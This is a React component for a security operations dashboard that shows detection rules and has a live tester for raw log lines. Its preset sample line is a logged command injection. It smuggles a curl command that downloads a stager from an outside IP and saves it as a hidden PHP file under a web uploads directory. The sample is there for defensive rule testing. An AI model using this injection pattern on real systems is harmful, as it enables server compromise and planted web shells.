import React, { useMemo, useState } from 'react';
import { FlaskConical, Play } from 'lucide-react';
import { DetectionRule, LogEvent, SeverityLevel } from '../types/soc';
import { evaluateEventAgainstRules, extractIocsFromRaw } from '../utils/logEngine';

interface DetectionRulesViewProps {
  rules: DetectionRule[];
  events: LogEvent[];
  onToggleRule: (ruleId: string) => void;
}

const SEVERITY_TEXT: Record<SeverityLevel, string> = {
  critical: 'text-red-600 dark:text-red-400',
  high: 'text-amber-600 dark:text-amber-400',
  medium: 'text-sky-600 dark:text-sky-400',
  low: 'text-slate-600 dark:text-slate-400',
  info: 'text-emerald-600 dark:text-emerald-400',
};

const SAMPLE_TEST_LINE =
  '91.214.124.18 - - [14/Oct/2026:01:26:55 +0000] "GET /api/v1/export?report_id=104%3Bcurl+-s+http://45.142.212.61/stager.txt+-o+/var/www/html/uploads/.cache_sync.php HTTP/1.1" 200 41';

export const DetectionRulesView: React.FC<DetectionRulesViewProps> = ({
  rules,
  events,
  onToggleRule,
}) => {
  const [testLine, setTestLine] = useState(SAMPLE_TEST_LINE);

  const ruleHitCounts = useMemo(() => {
    const counts = new Map<string, number>();
    for (const rule of rules) counts.set(rule.id, 0);
    for (const ev of events) {
      if (ev.ruleId && counts.has(ev.ruleId)) {
        counts.set(ev.ruleId, (counts.get(ev.ruleId) ?? 0) + 1);
      }
    }
    return counts;
  }, [rules, events]);

  const liveTestResult = useMemo(() => {
    if (!testLine.trim()) return null;
    const dummyEvent: LogEvent = {
      id: 'TEST-001',
      timestamp: new Date().toISOString(),
      source: 'custom_ingest.log',
      host: 'test-sandbox',
      srcIp: '0.0.0.0',
      destIp: '10.24.12.18',
      user: '-',
      severity: 'info',
      phase: 'Normal Operations',
      summary: testLine,
      raw: testLine,
    };
    const res = evaluateEventAgainstRules(dummyEvent, rules);
    const iocs = extractIocsFromRaw(testLine);
    return { ...res, iocs };
  }, [testLine, rules]);

  const enabledCount = rules.filter((r) => r.enabled).length;

  return (
    <div className="space-y-8">
      <div className="flex flex-col md:flex-row md:items-end justify-between gap-4 pb-5 border-b border-slate-200 dark:border-slate-800/80">
        <div className="space-y-1.5">
          <div className="text-xs font-mono text-slate-500 dark:text-slate-400 tabular-nums">
            {enabledCount} of {rules.length} signatures active · Real-time rule evaluation
          </div>
          <h1 className="font-display text-2xl font-bold tracking-tight text-slate-900 dark:text-white">
            Detection Rules & Live Signature Tester
          </h1>
          <p className="text-sm text-slate-600 dark:text-slate-400 max-w-2xl">
            Toggle individual rules below to immediately observe their impact on alerts, severity metrics, and kill-chain coverage across the dashboard.
          </p>
        </div>
      </div>

      {/* Live Signature Tester */}
      <section className="p-6 rounded-xl bg-white dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80 space-y-4">
        <div className="flex items-center justify-between gap-3">
          <div className="flex items-center gap-2">
            <FlaskConical className="w-4 h-4 text-blue-500" />
            <h2 className="font-display text-base font-semibold text-slate-900 dark:text-white">
              Live Signature Evaluator
            </h2>
          </div>
          <button
            type="button"
            onClick={() => setTestLine(SAMPLE_TEST_LINE)}
            className="glass-btn px-3 py-1.5 text-xs"
          >
            <Play className="w-3 h-3" />
            <span>Load Sample Exploit Line</span>
          </button>
        </div>

        <input
          type="text"
          value={testLine}
          onChange={(e) => setTestLine(e.target.value)}
          placeholder="Enter any raw log line to test against enabled Drumline II rules..."
          className="w-full rounded-xl bg-slate-50 dark:bg-[#0A0F1A] border border-slate-200 dark:border-slate-800 px-4 py-3 font-mono text-xs text-slate-900 dark:text-slate-100 focus:outline-none focus:ring-2 focus:ring-blue-500"
        />

        {liveTestResult && (
          <div className="pt-3 border-t border-slate-100 dark:border-slate-800/80 flex flex-wrap items-center justify-between gap-4 text-xs">
            <div className="space-y-1">
              {liveTestResult.matchedRule ? (
                <>
                  <div className="font-medium text-slate-900 dark:text-white">
                    Matched{' '}
                    <span className="font-mono text-blue-600 dark:text-blue-400">
                      {liveTestResult.matchedRule.id}
                    </span>{' '}
                    — {liveTestResult.matchedRule.name}
                  </div>
                  <div className="text-slate-500 dark:text-slate-400 font-mono">
                    Severity:{' '}
                    <span className={`font-semibold uppercase ${SEVERITY_TEXT[liveTestResult.effectiveSeverity]}`}>
                      {liveTestResult.effectiveSeverity}
                    </span>{' '}
                    · Phase: {liveTestResult.effectivePhase} · MITRE: {liveTestResult.effectiveMitreId}
                  </div>
                </>
              ) : (
                <div className="text-emerald-600 dark:text-emerald-400 font-medium">
                  No active rule triggered — classified as benign / informational traffic.
                </div>
              )}
            </div>

            {liveTestResult.iocs.length > 0 && (
              <div className="font-mono text-amber-600 dark:text-amber-400">
                Extracted IOCs: {liveTestResult.iocs.join(', ')}
              </div>
            )}
          </div>
        )}
      </section>

      {/* Active Rules Table */}
      <section className="rounded-xl bg-white dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80 overflow-hidden">
        <div className="overflow-x-auto">
          <table className="w-full text-left border-collapse text-xs">
            <thead>
              <tr className="border-b border-slate-200 dark:border-slate-800/80 text-slate-500 dark:text-slate-400">
                <th className="py-3.5 pl-6 pr-3">Rule ID</th>
                <th className="py-3.5 px-3">Detection Signature</th>
                <th className="py-3.5 px-3">MITRE / Phase</th>
                <th className="py-3.5 px-3">Severity</th>
                <th className="py-3.5 px-3 text-right">Hits</th>
                <th className="py-3.5 pl-3 pr-6 text-right">State</th>
              </tr>
            </thead>
            <tbody className="divide-y divide-slate-100 dark:divide-slate-800/70">
              {rules.map((rule) => {
                const hits = ruleHitCounts.get(rule.id) ?? 0;
                return (
                  <tr
                    key={rule.id}
                    className={rule.enabled ? '' : 'opacity-55 transition-opacity'}
                  >
                    <td className="py-4 pl-6 pr-3 font-mono font-semibold text-slate-900 dark:text-white whitespace-nowrap align-top">
                      <div>{rule.id}</div>
                      <div className="text-[11px] font-normal text-slate-400 mt-0.5">
                        {rule.sourceFilter}
                      </div>
                    </td>
                    <td className="py-4 px-3 max-w-md align-top space-y-1">
                      <div className="font-medium text-sm text-slate-900 dark:text-white">
                        {rule.name}
                      </div>
                      <div className="text-slate-500 dark:text-slate-400 leading-relaxed">
                        {rule.description}
                      </div>
                      <div className="font-mono text-[11px] text-slate-400 dark:text-slate-500 truncate max-w-sm">
                        regex: {rule.pattern}
                      </div>
                    </td>
                    <td className="py-4 px-3 align-top whitespace-nowrap">
                      <div className="font-mono text-blue-600 dark:text-blue-400">
                        {rule.mitreId}
                      </div>
                      <div className="text-slate-500 dark:text-slate-400 mt-0.5">
                        {rule.phase}
                      </div>
                    </td>
                    <td className="py-4 px-3 align-top whitespace-nowrap">
                      <span className={`font-semibold capitalize ${SEVERITY_TEXT[rule.severity]}`}>
                        {rule.severity}
                      </span>
                      <div className="text-[11px] text-slate-400 mt-0.5">
                        FP: {rule.falsePositiveRate}
                      </div>
                    </td>
                    <td className="py-4 px-3 font-mono text-right text-slate-900 dark:text-white align-top tabular-nums">
                      {hits}
                    </td>
                    <td className="py-4 pl-3 pr-6 text-right align-top">
                      <button
                        type="button"
                        onClick={() => onToggleRule(rule.id)}
                        className="glass-btn px-3 py-1.5 text-xs"
                      >
                        {rule.enabled ? 'Enabled' : 'Disabled'}
                      </button>
                    </td>
                  </tr>
                );
              })}
            </tbody>
          </table>
        </div>
      </section>
    </div>
  );
};
